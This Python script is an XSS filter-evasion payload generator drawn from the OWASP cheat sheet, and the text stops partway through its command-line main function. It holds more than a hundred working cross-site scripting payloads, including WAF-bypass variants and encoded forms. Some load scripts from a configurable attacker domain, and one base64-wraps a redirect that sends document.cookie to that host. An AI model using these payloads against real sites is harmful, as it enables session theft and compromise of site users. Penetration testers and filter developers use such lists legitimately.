#!/usr/bin/env python3
"""
XSS Filter Evasion Payload Generator
Based on OWASP XSS Filter Evasion Cheat Sheet
"""

import base64
import urllib.parse
import random
import string
from typing import Dict, List, Optional, Callable
import json
import argparse
import sys

class XSSPayloadGenerator:
    """Generate XSS filter evasion payloads from the OWASP cheat sheet"""
    
    def __init__(self, attacker_domain: str = "attacker.com", 
                 attacker_ip: str = "192.168.1.100"):
        self.attacker_domain = attacker_domain
        self.attacker_ip = attacker_ip
        self.payloads = {}
        self._register_payloads()
    
    def _register_payloads(self):
        """Register all payload generation methods"""
        self.payloads = {
            # Basic Tests
            "1_basic_xss": self.basic_xss,
            "2_polyglot": self.polyglot,
            
            # Malformed Tags
            "3_malformed_a_quotes": self.malformed_a_quotes,
            "4_malformed_a_no_quotes": self.malformed_a_no_quotes,
            "5_malformed_img": self.malformed_img,
            
            # JavaScript Encoding
            "6_fromcharcode": self.fromcharcode,
            "7_img_onerror_encoded": self.img_onerror_encoded,
            
            # IMG Tags
            "8_img_src_hash": self.img_src_hash,
            "9_img_src_empty": self.img_src_empty,
            "10_img_src_missing": self.img_src_missing,
            "11_img_onerror": self.img_onerror,
            "12_img_dynsrc": self.img_dynsrc,
            "13_img_lowsrc": self.img_lowsrc,
            "14_img_vbscript": self.img_vbscript,
            "15_img_embedded_commands": self.img_embedded_commands,
            "16_img_style_expression": self.img_style_expression,
            
            # HTML Character References
            "17_decimal_html": self.decimal_html,
            "18_decimal_no_semicolon": self.decimal_no_semicolon,
            "19_hex_no_semicolon": self.hex_no_semicolon,
            
            # Whitespace Attacks
            "20_embedded_tab": self.embedded_tab,
            "21_encoded_tab": self.encoded_tab,
            "22_newline": self.newline_attack,
            "23_carriage_return": self.carriage_return,
            "24_null_char": self.null_char,
            "25_spaces_meta": self.spaces_meta,
            
            # Non-Alpha-Non-Digit
            "26_non_alpha": self.non_alpha,
            "27_body_special": self.body_special,
            "28_script_slash": self.script_slash,
            
            # Bracket Manipulation
            "29_extraneous_brackets": self.extraneous_brackets,
            "30_no_closing_script": self.no_closing_script,
            "31_protocol_resolution": self.protocol_resolution,
            "32_half_open": self.half_open,
            
            # Script Escapes
            "33_escape_escape": self.escape_escape,
            "34_close_script": self.close_script,
            "35_end_title": self.end_title,
            
            # Input Body Form
            "36_input_image": self.input_image,
            "37_body_background": self.body_background,
            "38_body_onload": self.body_onload,
            
            # CSS Attacks
            "39_list_style_image": self.list_style_image,
            "40_style_sheet": self.style_sheet,
            "41_remote_css": self.remote_css,
            "42_remote_css_import": self.remote_css_import,
            "43_remote_css_moz": self.remote_css_moz,
            "44_style_break": self.style_break,
            "45_style_expression_break": self.style_expression_break,
            "46_style_background_image": self.style_background_image,
            "47_style_background": self.style_background,
            "48_style_background_alt": self.style_background_alt,
            "49_anonymous_style": self.anonymous_style,
            "50_htc_file": self.htc_file,
            
            # SVG/Modern
            "51_svg_onload": self.svg_onload,
            "52_es6": self.es6,
            
            # Media/Object
            "54_bgsound": self.bgsound,
            "55_js_includes": self.js_includes,
            "56_iframe": self.iframe,
            "57_iframe_event": self.iframe_event,
            "58_frame": self.frame,
            "59_table": self.table,
            "60_td": self.td,
            "61_object": self.object_tag,
            "62_embed_svg": self.embed_svg,
            
            # DIV Attacks
            "63_div_background_image": self.div_background_image,
            "64_div_unicode": self.div_unicode,
            "65_div_extra_chars": self.div_extra_chars,
            "66_div_expression": self.div_expression,
            
            # XML/Data Islands
            "67_xml_data_island": self.xml_data_island,
            "68_xml_local": self.xml_local,
            "69_html_time": self.html_time,
            
            # Meta Tags
            "70_meta_refresh": self.meta_refresh,
            "71_meta_data": self.meta_data,
            "72_meta_extra_param": self.meta_extra_param,
            "73_meta_cookie": self.meta_cookie,
            
            # Special Browser
            "74_downlevel_hidden": self.downlevel_hidden,
            "75_base_tag": self.base_tag,
            "76_us_ascii": self.us_ascii,
            
            # Server Side
            "77_ssi": self.ssi,
            "78_php": self.php,
            
            # Filename
            "79_js_as_image": self.js_as_image,
            
            # URL Evasion
            "80_ip_hostname": self.ip_hostname,
            "81_url_encoded": self.url_encoded,
            "82_dword": self.dword,
            "83_hex_ip": self.hex_ip,
            "84_octal_ip": self.octal_ip,
            "85_base64_eval": self.base64_eval,
            "86_mixed_encoding": self.mixed_encoding,
            "87_protocol_bypass": self.protocol_bypass,
            "88_remove_cname": self.remove_cname,
            "89_extra_dot": self.extra_dot,
            "90_js_location": self.js_location,
            "91_content_replace": self.content_replace,
            
            # Quote Encapsulation
            "92_quote_encap_1": self.quote_encap_1,
            "93_quote_encap_2": self.quote_encap_2,
            "94_quote_encap_3": self.quote_encap_3,
            "95_quote_encap_4": self.quote_encap_4,
            "96_quote_encap_5": self.quote_encap_5,
            "97_quote_encap_6": self.quote_encap_6,
            "98_quote_encap_7": self.quote_encap_7,
            
            # HTTP Parameter Pollution
            "99_hpp": self.hpp,
            
            # WAF Bypass
            "100_waf_onerror": self.waf_onerror,
            "101_waf_video": self.waf_video,
            "102_waf_input": self.waf_input,
            "103_waf_applet": self.waf_applet,
            "104_waf_isindex": self.waf_isindex,
            "105_waf_charcode": self.waf_charcode,
            "106_waf_x_x": self.waf_x_x,
            "107_waf_iframe": self.waf_iframe,
            "108_waf_object": self.waf_object,
            "109_waf_isindex_image": self.waf_isindex_image,
            "110_waf_eval": self.waf_eval,
            "111_waf_unicode": self.waf_unicode,
            "112_waf_iframe_data": self.waf_iframe_data,
            "113_waf_meta_newline": self.waf_meta_newline,
        }
    
    # ============ PAYLOAD GENERATION METHODS ============
    
    def basic_xss(self) -> str:
        return f'<SCRIPT SRC=https://cdn.jsdelivr.net/gh/Moksh45/host-xss.rocks/index.js></SCRIPT>'
    
    def polyglot(self) -> str:
        return '''javascript:/*--></title></style></textarea></script></xmp>
<svg/onload='+/"`/+/onmouseover=1/+/[*/[]/+alert(42);//'>'''
    
    def malformed_a_quotes(self) -> str:
        return '<a onmouseover="alert(document.cookie)">xxs link</a>'
    
    def malformed_a_no_quotes(self) -> str:
        return '<a onmouseover=alert(document.cookie)>xxs link</a>'
    
    def malformed_img(self) -> str:
        return '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\\>'
    
    def fromcharcode(self) -> str:
        return '<a href="javascript:alert(String.fromCharCode(88,83,83))">Click Me!</a>'
    
    def img_onerror_encoded(self) -> str:
        return '''<img src=x onerror="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">'''
    
    def img_src_hash(self) -> str:
        return '<IMG SRC=# onmouseover="alert(\'xxs\')">'
    
    def img_src_empty(self) -> str:
        return '<IMG SRC= onmouseover="alert(\'xxs\')">'
    
    def img_src_missing(self) -> str:
        return '<IMG onmouseover="alert(\'xxs\')">'
    
    def img_onerror(self) -> str:
        return '<IMG SRC=/ onerror="alert(String.fromCharCode(88,83,83))"></img>'
    
    def img_dynsrc(self) -> str:
        return '<IMG DYNSRC="javascript:alert(\'XSS\')">'
    
    def img_lowsrc(self) -> str:
        return '<IMG LOWSRC="javascript:alert(\'XSS\')">'
    
    def img_vbscript(self) -> str:
        return '<IMG SRC=\'vbscript:msgbox("XSS")\'>'
    
    def img_embedded_commands(self) -> str:
        return f'<IMG SRC="http://{self.attacker_domain}/somecommand.php?somevariables=maliciouscode">'
    
    def img_style_expression(self) -> str:
        return '''exp/*<A STYLE='no\\xss:noxss("*//*");
xss:ex/*XSS*//*/*/pression(alert("XSS"))'>'''
    
    def decimal_html(self) -> str:
        return '''<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">Click Me!</a>'''
    
    def decimal_no_semicolon(self) -> str:
        return '''<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">Click Me</a>'''
    
    def hex_no_semicolon(self) -> str:
        return '''<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29">Click Me</a>'''
    
    def embedded_tab(self) -> str:
        return '<a href="jav   ascript:alert(\'XSS\');">Click Me</a>'
    
    def encoded_tab(self) -> str:
        return '<a href="jav&#x09;ascript:alert(\'XSS\');">Click Me</a>'
    
    def newline_attack(self) -> str:
        return '<a href="jav&#x0A;ascript:alert(\'XSS\');">Click Me</a>'
    
    def carriage_return(self) -> str:
        return '<a href="jav&#x0D;ascript:alert(\'XSS\');">Click Me</a>'
    
    def null_char(self) -> str:
        return f'<IMG SRC="java\\0script:alert(\\"XSS\\")">'
    
    def spaces_meta(self) -> str:
        return '<a href=" &#14;  javascript:alert(\'XSS\');">Click Me</a>'
    
    def non_alpha(self) -> str:
        return f'<SCRIPT/XSS SRC="http://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def body_special(self) -> str:
        return '<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert("XSS")>'
    
    def script_slash(self) -> str:
        return f'<SCRIPT/SRC="http://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def extraneous_brackets(self) -> str:
        return '<<SCRIPT>alert("XSS");//<\\<</SCRIPT>'
    
    def no_closing_script(self) -> str:
        return f'<SCRIPT SRC=http://{self.attacker_domain}/xss.js?< B >'
    
    def protocol_resolution(self) -> str:
        return f'<SCRIPT SRC=//{self.attacker_domain}/.j>'
    
    def half_open(self) -> str:
        return '<IMG SRC="`<javascript:alert>`(\'XSS\')"'
    
    def escape_escape(self) -> str:
        return '\\";alert(\'XSS\');//'
    
    def close_script(self) -> str:
        return '</script><script>alert(\'XSS\');</script>'
    
    def end_title(self) -> str:
        return '</TITLE><SCRIPT>alert("XSS");</SCRIPT>'
    
    def input_image(self) -> str:
        return '<INPUT TYPE="IMAGE" SRC="javascript:alert(\'XSS\');">'
    
    def body_background(self) -> str:
        return '<BODY BACKGROUND="javascript:alert(\'XSS\')">'
    
    def body_onload(self) -> str:
        return '<BODY ONLOAD=alert(\'XSS\')>'
    
    def list_style_image(self) -> str:
        return '<STYLE>li {list-style-image: url("javascript:alert(\'XSS\')");}</STYLE><UL><LI>XSS</br>'
    
    def style_sheet(self) -> str:
        return '<LINK REL="stylesheet" HREF="javascript:alert(\'XSS\');">'
    
    def remote_css(self) -> str:
        return f'<LINK REL="stylesheet" HREF="http://{self.attacker_domain}/xss.css">'
    
    def remote_css_import(self) -> str:
        return f'<STYLE>@import\'http://{self.attacker_domain}/xss.css\';</STYLE>'
    
    def remote_css_moz(self) -> str:
        return f'<STYLE>BODY{{-moz-binding:url("http://{self.attacker_domain}/xssmoz.xml#xss")}}</STYLE>'
    
    def style_break(self) -> str:
        return '<STYLE>@im\\port\'\\ja\\vasc\\ript:alert("XSS")\';</STYLE>'
    
    def style_expression_break(self) -> str:
        return '<IMG STYLE="xss:expr/*XSS*/ession(alert(\'XSS\'))">'
    
    def style_background_image(self) -> str:
        return '<STYLE>.XSS{background-image:url("javascript:alert(\'XSS\')");}</STYLE><A CLASS=XSS></A>'
    
    def style_background(self) -> str:
        return '<STYLE type="text/css">BODY{background:url("javascript:alert(\'XSS\')")}</STYLE>'
    
    def style_background_alt(self) -> str:
        return '<STYLE type="text/css">BODY{background:url("<javascript:alert>(\'XSS\')")}</STYLE>'
    
    def anonymous_style(self) -> str:
        return '<XSS STYLE="xss:expression(alert(\'XSS\'))">'
    
    def htc_file(self) -> str:
        return f'<XSS STYLE="behavior: url({self.attacker_domain}/xss.htc);">'
    
    def svg_onload(self) -> str:
        return '<svg/onload=alert(\'XSS\')>'
    
    def es6(self) -> str:
        return 'Set.constructor`alert\\x28document.domain\\x29'
    
    def bgsound(self) -> str:
        return '<BGSOUND SRC="javascript:alert(\'XSS\');">'
    
    def js_includes(self) -> str:
        return '<BR SIZE="&{alert(\'XSS\')}">'
    
    def iframe(self) -> str:
        return '<IFRAME SRC="javascript:alert(\'XSS\');"></IFRAME>'
    
    def iframe_event(self) -> str:
        return '<IFRAME SRC=# onmouseover="alert(document.cookie)"></IFRAME>'
    
    def frame(self) -> str:
        return '<FRAMESET><FRAME SRC="javascript:alert(\'XSS\');"></FRAMESET>'
    
    def table(self) -> str:
        return '<TABLE BACKGROUND="javascript:alert(\'XSS\')">'
    
    def td(self) -> str:
        return '<TABLE><TD BACKGROUND="javascript:alert(\'XSS\')">'
    
    def object_tag(self) -> str:
        return f'<OBJECT TYPE="text/x-scriptlet" DATA="http://{self.attacker_domain}/scriptlet.html"></OBJECT>'
    
    def embed_svg(self) -> str:
        svg = '''PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg=='''
        return f'<EMBED SRC="data:image/svg+xml;base64,{svg}" type="image/svg+xml" AllowScriptAccess="always"></EMBED>'
    
    def div_background_image(self) -> str:
        return '<DIV STYLE="background-image: url(javascript:alert(\'XSS\'))">'
    
    def div_unicode(self) -> str:
        return '''<DIV STYLE="background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029">'''
    
    def div_extra_chars(self) -> str:
        return '<DIV STYLE="background-image: url(\\x01javascript:alert(\'XSS\'))">'
    
    def div_expression(self) -> str:
        return '<DIV STYLE="width: expression(alert(\'XSS\'));">'
    
    def xml_data_island(self) -> str:
        return '''<XML ID="xss"><I><B><IMG SRC="javas<!-- -->cript:alert('XSS')"></B></I></XML>
<SPAN DATASRC="#xss" DATAFLD="B" DATAFORMATAS="HTML"></SPAN>'''
    
    def xml_local(self) -> str:
        return f'''<XML SRC="xsstest.xml" ID=I></XML>
<SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>'''
    
    def html_time(self) -> str:
        return '''<HTML><BODY>
<?xml:namespace prefix="t" ns="urn:schemas-microsoft-com:time">
<?import namespace="t" implementation="#default#time2">
<t:set attributeName="innerHTML" to="XSS<SCRIPT DEFER>alert("XSS")</SCRIPT>">
</BODY></HTML>'''
    
    def meta_refresh(self) -> str:
        return '<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:alert(\'XSS\');">'
    
    def meta_data(self) -> str:
        b64 = base64.b64encode(b"<script>alert('XSS')</script>").decode()
        return f'<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html base64,{b64}">'
    
    def meta_extra_param(self) -> str:
        return '<META HTTP-EQUIV="refresh" CONTENT="0; URL=http://;URL=javascript:alert(\'XSS\');">'
    
    def meta_cookie(self) -> str:
        return '<META HTTP-EQUIV="Set-Cookie" Content="USERID=<SCRIPT>alert(\'XSS\')</SCRIPT>">'
    
    def downlevel_hidden(self) -> str:
        return '''<!--[if gte IE 4]>
<SCRIPT>alert('XSS');</SCRIPT>
<![endif]-->'''
    
    def base_tag(self) -> str:
        return '<BASE HREF="javascript:alert(\'XSS\');//">'
    
    def us_ascii(self) -> str:
        return '\xbcscript\xbealert(\xa2XSS\xa2)\xbc/script\xbe'
    
    def ssi(self) -> str:
        return f'''<!--#exec cmd="/bin/echo '<SCR'"--><!--#exec cmd="/bin/echo 'IPT SRC=http://{self.attacker_domain}/xss.js></SCRIPT>'"-->'''
    
    def php(self) -> str:
        return '''<? echo('<SCR)';
echo('IPT>alert("XSS")</SCRIPT>'); ?>'''
    
    def js_as_image(self) -> str:
        return f'<SCRIPT SRC="http://{self.attacker_domain}/xss.jpg"></SCRIPT>'
    
    def ip_hostname(self) -> str:
        return f'<A HREF="http://{self.attacker_ip}/">XSS</A>'
    
    def url_encoded(self) -> str:
        encoded = urllib.parse.quote(self.attacker_domain)
        return f'<A HREF="http://{encoded}/">XSS</A>'
    
    def dword(self) -> str:
        # Convert IP to DWORD
        parts = self.attacker_ip.split('.')
        dword = 0
        for i, part in enumerate(parts):
            dword = (dword << 8) | int(part)
        return f'<A HREF="http://{dword}/">XSS</A>'
    
    def hex_ip(self) -> str:
        parts = self.attacker_ip.split('.')
        hex_parts = [f'0x{int(p):x}' for p in parts]
        return f'<A HREF="http://{'.'.join(hex_parts)}/">XSS</A>'
    
    def octal_ip(self) -> str:
        parts = self.attacker_ip.split('.')
        octal_parts = [f'0{int(p):o}' for p in parts]
        return f'<A HREF="http://{'.'.join(octal_parts)}/">XSS</A>'
    
    def base64_eval(self) -> str:
        payload = f'document.location="http://{self.attacker_domain}/"+document.cookie'
        b64 = base64.b64encode(payload.encode()).decode()
        return f'<img onload="eval(atob(\'{b64}\'))">'
    
    def mixed_encoding(self) -> str:
        return f'<A HREF="h\\ntt  p://6   6.{self.attacker_ip.replace(".", ".0")}/">XSS</A>'
    
    def protocol_bypass(self) -> str:
        return f'<A HREF="//{self.attacker_domain}/">XSS</A>'
    
    def remove_cname(self) -> str:
        return f'<A HREF="http://{self.attacker_domain.replace("www.", "")}/">XSS</A>'
    
    def extra_dot(self) -> str:
        return f'<A HREF="http://{self.attacker_domain}./">XSS</A>'
    
    def js_location(self) -> str:
        return f'<A HREF="javascript:document.location=\'http://{self.attacker_domain}/\'">XSS</A>'
    
    def content_replace(self) -> str:
        return f'<A HREF="http://{self.attacker_domain}/ogle.com/">XSS</A>'
    
    def quote_encap_1(self) -> str:
        return f'<SCRIPT a=">" SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_2(self) -> str:
        return f'<SCRIPT =">" SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_3(self) -> str:
        return f'<SCRIPT a=">" \'\' SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_4(self) -> str:
        return f'<SCRIPT "a=\'>\'" SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_5(self) -> str:
        return f'<SCRIPT a=`>` SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_6(self) -> str:
        return f'<SCRIPT a=">\'>" SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def quote_encap_7(self) -> str:
        return f'<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="httx://{self.attacker_domain}/xss.js"></SCRIPT>'
    
    def hpp(self) -> str:
        return '''Content Page Link:
<a href="/share?content_type=1&title=This is a regular title&amp;content_type=1;alert(1)">Share</a>

Share Page Output:
<script>
var contentType = 1; alert(1);
var title = "This is a regular title";
</script>'''
    
    def waf_onerror(self) -> str:
        return '<Img src = x onerror = "javascript: window.onerror = alert; throw XSS">'
    
    def waf_video(self) -> str:
        return '<Video> <source onerror = "javascript: alert (XSS)">'
    
    def waf_input(self) -> str:
        return '<Input value = "XSS" type = text>'
    
    def waf_applet(self) -> str:
        return '<applet code="javascript:confirm(document.cookie);">'
    
    def waf_isindex(self) -> str:
        return '<isindex x="javascript:" onmouseover="alert(XSS)">'
    
    def waf_charcode(self) -> str:
        return '"></SCRIPT>”>\'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>'
    
    def waf_x_x(self) -> str:
        return '"><img src="x:x" onerror="alert(XSS)">'
    
    def waf_iframe(self) -> str:
        return '"><iframe src="javascript:alert(XSS)">'
    
    def waf_object(self) -> str:
        return '<object data="javascript:alert(XSS)">'
    
    def waf_isindex_image(self) -> str:
        return '<isindex type=image src=1 onerror=alert(XSS)>'
    
    def waf_eval(self) -> str:
        return '<img src=x:alert(alt) onerror=eval(src) alt=0>'
    
    def waf_unicode(self) -> str:
        return '<img src="x:gif" onerror="window[\'al\\u0065rt\'](0)"></img>'
    
    def waf_iframe_data(self) -> str:
        return '<iframe/src="data:text/html,<svg onload=alert(1)>">'
    
    def waf_meta_newline(self) -> str:
        return '<meta content="&NewLine; 1 &NewLine;; JAVASCRIPT&colon; alert(1)" http-equiv="refresh"/>'
    
    # ============ UTILITY METHODS ============
    
    def get_payload(self, key: str) -> Optional[str]:
        """Get a specific payload by key"""
        if key in self.payloads:
            return self.payloads[key]()
        return None
    
    def get_payloads_by_category(self, category: str) -> Dict[str, str]:
        """Get all payloads in a category"""
        result = {}
        for key in self.payloads:
            if key.startswith(category):
                result[key] = self.payloads[key]()
        return result
    
    def list_payloads(self) -> Dict[str, str]:
        """List all available payloads with descriptions"""
        descriptions = {
            "1_basic_xss": "Basic XSS without filter evasion",
            "2_polyglot": "Polyglot payload for multiple contexts",
            "3_malformed_a_quotes": "Malformed A tag with quotes",
            "4_malformed_a_no_quotes": "Malformed A tag without quotes",
            "5_malformed_img": "Malformed IMG tag",
            "6_fromcharcode": "fromCharCode encoding",
            "7_img_onerror_encoded": "IMG onerror with HTML encoding",
            "8_img_src_hash": "IMG SRC with hash",
            "9_img_src_empty": "IMG SRC empty",
            "10_img_src_missing": "IMG SRC missing",
            "11_img_onerror": "IMG onerror",
            "12_img_dynsrc": "IMG DYNSRC",
            "13_img_lowsrc": "IMG LOWSRC",
            "14_img_vbscript": "VBscript in image",
            "15_img_embedded_commands": "IMG with embedded commands",
            "16_img_style_expression": "IMG with style expression",
            "17_decimal_html": "Decimal HTML character references",
            "18_decimal_no_semicolon": "Decimal HTML without semicolons",
            "19_hex_no_semicolon": "Hex HTML without semicolons",
            "20_embedded_tab": "Embedded tab",
            "21_encoded_tab": "Encoded tab",
            "22_newline": "Newline attack",
            "23_carriage_return": "Carriage return",
            "24_null_char": "Null character",
            "25_spaces_meta": "Spaces and meta chars",
            "26_non_alpha": "Non-alpha-non-digit",
            "27_body_special": "Body with special chars",
            "28_script_slash": "Script with slash",
            "29_extraneous_brackets": "Extraneous brackets",
            "30_no_closing_script": "No closing script",
            "31_protocol_resolution": "Protocol resolution",
            "32_half_open": "Half open vector",
            "33_escape_escape": "Escaping JavaScript escapes",
            "34_close_script": "Close script block",
            "35_end_title": "End title tag",
            "36_input_image": "Input image",
            "37_body_background": "Body background",
            "38_body_onload": "Body onload",
            "39_list_style_image": "List style image",
            "40_style_sheet": "Style sheet",
            "41_remote_css": "Remote style sheet",
            "42_remote_css_import": "Remote CSS import",
            "43_remote_css_moz": "Remote CSS for Firefox",
            "44_style_break": "Style break",
            "45_style_expression_break": "Style expression break",
            "46_style_background_image": "Style background image",
            "47_style_background": "Style background",
            "48_style_background_alt": "Style background alternative",
            "49_anonymous_style": "Anonymous style",
            "50_htc_file": "HTC file",
            "51_svg_onload": "SVG onload",
            "52_es6": "ECMAScript 6",
            "54_bgsound": "BGSOUND",
            "55_js_includes": "JavaScript includes",
            "56_iframe": "IFRAME",
            "57_iframe_event": "IFRAME event based",
            "58_frame": "FRAME",
            "59_table": "TABLE",
            "60_td": "TD",
            "61_object": "OBJECT tag",
            "62_embed_svg": "EMBED SVG",
            "63_div_background_image": "DIV background image",
            "64_div_unicode": "DIV with Unicode",
            "65_div_extra_chars": "DIV with extra characters",
            "66_div_expression": "DIV expression",
            "67_xml_data_island": "XML data island",
            "68_xml_local": "Local XML",
            "69_html_time": "HTML+TIME",
            "70_meta_refresh": "META refresh",
            "71_meta_data": "META with data",
            "72_meta_extra_param": "META with extra param",
            "73_meta_cookie": "META cookie manipulation",
            "74_downlevel_hidden": "Downlevel hidden block",
            "75_base_tag": "BASE tag",
            "76_us_ascii": "US-ASCII encoding",
            "77_ssi": "SSI",
            "78_php": "PHP",
            "79_js_as_image": "JS as image",
            "80_ip_hostname": "IP hostname",
            "81_url_encoded": "URL encoded",
            "82_dword": "DWORD encoding",
            "83_hex_ip": "Hex IP",
            "84_octal_ip": "Octal IP",
            "85_base64_eval": "Base64 eval",
            "86_mixed_encoding": "Mixed encoding",
            "87_protocol_bypass": "Protocol bypass",
            "88_remove_cname": "Remove CNAME",
            "89_extra_dot": "Extra dot",
            "90_js_location": "JavaScript location",
            "91_content_replace": "Content replace",
            "92_quote_encap_1": "Quote encapsulation 1",
            "93_quote_encap_2": "Quote encapsulation 2",
            "94_quote_encap_3": "Quote encapsulation 3",
            "95_quote_encap_4": "Quote encapsulation 4",
            "96_quote_encap_5": "Quote encapsulation 5",
            "97_quote_encap_6": "Quote encapsulation 6",
            "98_quote_encap_7": "Quote encapsulation 7",
            "99_hpp": "HTTP Parameter Pollution",
            "100_waf_onerror": "WAF bypass - onerror",
            "101_waf_video": "WAF bypass - video",
            "102_waf_input": "WAF bypass - input",
            "103_waf_applet": "WAF bypass - applet",
            "104_waf_isindex": "WAF bypass - isindex",
            "105_waf_charcode": "WAF bypass - charcode",
            "106_waf_x_x": "WAF bypass - x:x",
            "107_waf_iframe": "WAF bypass - iframe",
            "108_waf_object": "WAF bypass - object",
            "109_waf_isindex_image": "WAF bypass - isindex image",
            "110_waf_eval": "WAF bypass - eval",
            "111_waf_unicode": "WAF bypass - unicode",
            "112_waf_iframe_data": "WAF bypass - iframe data",
            "113_waf_meta_newline": "WAF bypass - meta newline",
        }
        return descriptions
    
    def save_payloads_to_file(self, filename: str = "xss_payloads.txt", 
                              categories: List[str] = None):
        """Save all payloads to a file"""
        with open(filename, 'w') as f:
            f.write("=" * 80 + "\n")
            f.write("XSS FILTER EVASION PAYLOADS\n")
            f.write(f"Attacker Domain: {self.attacker_domain}\n")
            f.write(f"Attacker IP: {self.attacker_ip}\n")
            f.write("=" * 80 + "\n\n")
            
            keys = list(self.payloads.keys())
            if categories:
                keys = [k for k in keys if any(k.startswith(c) for c in categories)]
            
            for key in keys:
                try:
                    payload = self.payloads[key]()
                    f.write(f"[{key}]\n")
                    f.write("-" * 40 + "\n")
                    f.write(payload + "\n\n")
                except Exception as e:
                    f.write(f"[{key}] ERROR: {e}\n\n")
        
        print(f"[+] Saved {len(keys)} payloads to {filename}")
    
    def generate_html_test_page(self, filename: str = "xss_test.html"):
        """Generate an HTML test page with all payloads"""
        html = '''<!DOCTYPE html>
<html>
<head>
    <title>XSS Filter Evasion Test Page</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
        .payload { background: white; margin: 10px 0; padding: 10px; border: 1px solid #ddd; border-radius: 5px; }
        .payload-name { font-weight: bold; color: #d32f2f; }
        .payload-code { background: #f0f0f0; padding: 10px; margin: 5px 0; overflow-x: auto; font-family: monospace; }
        .test-area { border: 2px dashed #999; padding: 20px; margin: 10px 0; min-height: 50px; }
        .warning { background: #ffeb3b; padding: 10px; border-radius: 5px; margin-bottom: 20px; }
    </style>
</head>
<body>
    <h1>XSS Filter Evasion Test Page</h1>
    <div class="warning">
        <strong>WARNING:</strong> This page contains XSS payloads. Only use in controlled environments!
    </div>
    <p>Attacker Domain: ''' + self.attacker_domain + '''</p>
    <p>Attacker IP: ''' + self.attacker_ip + '''</p>
'''
        
        for key in self.payloads:
            try:
                payload = self.payloads[key]()
                # Escape for HTML display
                escaped = payload.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')
                html += f'''
    <div class="payload">
        <div class="payload-name">{key}</div>
        <div class="payload-code">{escaped}</div>
        <div class="test-area" id="test-{key}">
            <!-- Payload will be injected here -->
        </div>
    </div>
'''
            except Exception as e:
                continue
        
        html += '''
    <script>
        // Inject payloads into test areas
        // WARNING: This will execute the XSS payloads!
        console.log("XSS Test Page Loaded");
    </script>
</body>
</html>
'''
        with open(filename, 'w') as f:
            f.write(html)
        print(f"[+] Generated HTML test page: {filename}")
        print("[!] WARNING: Opening this page will execute XSS payloads!")


def main():
    parser = argparse.ArgumentParser(
        description='XSS Filter Evasion Payload Generator',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python xss_payloads.py -l                           # List all payloads
  python xss_payloads.py -g 1_basic_xss              # Generate a specific payload
  python xss_payloads.py -d attacker.com             # Set attacker domain
  python xss_payloads.py -i 192.168.1.100            # Set attacker IP
  python xss_payloads.py -c all -o payloads.txt      # Save all to file
  python xss_payloads.py --html                       # Generate HTML test page
  python xss_payloads.py --interactive               # Interactive mode
'''
    )
    
    parser.add_argument('-l', '--list', action='store_true',
                        help='List all available payloads')
    parser.add_argument('-g', '--generate', type=str,
                        help='Generate a specific payload by key')
    parser.add_argument('-d', '--domain', type=str, default='attacker.com',
                        help='Attacker domain (default: attacker.com)')
    parser.add_argument('-i', '--ip', type=str, default='192.168.1.100',
                        help='Attacker IP (default: 192.168.1.100)')
    parser.add_argument('-c', '--category', type=str,
                        choices=['all', 'basic', 'img', 'style', 'meta', 'waf', 'url'],
                        help='Category of payloads to generate')
    parser.add_argument('-o', '--output', type=str,
                        help='Output file to save payloads')
    parser.add_argument('--html', action='store_true',
                        help='Generate HTML test page')
    parser.add_argument('--interactive', action='store_true',
                        help='Interactive mode')
    
    args = parser.parse_args()
    
    generator = XSSPayloadGenerator(args.domain, args.ip)
    
    if args.interactive:
        interactive_mode(generator)
        return
    
    if args.list:
        descriptions = generator.list_payloads()
        print("\nAvailable Payloads:")
        print("-" * 60)
        for key, desc in descriptions.items():
            print(f"  {key:20s} - {desc}")
        print(f"\nTotal: {len(descriptions)} payloads")
        return
    
    if args.generate:
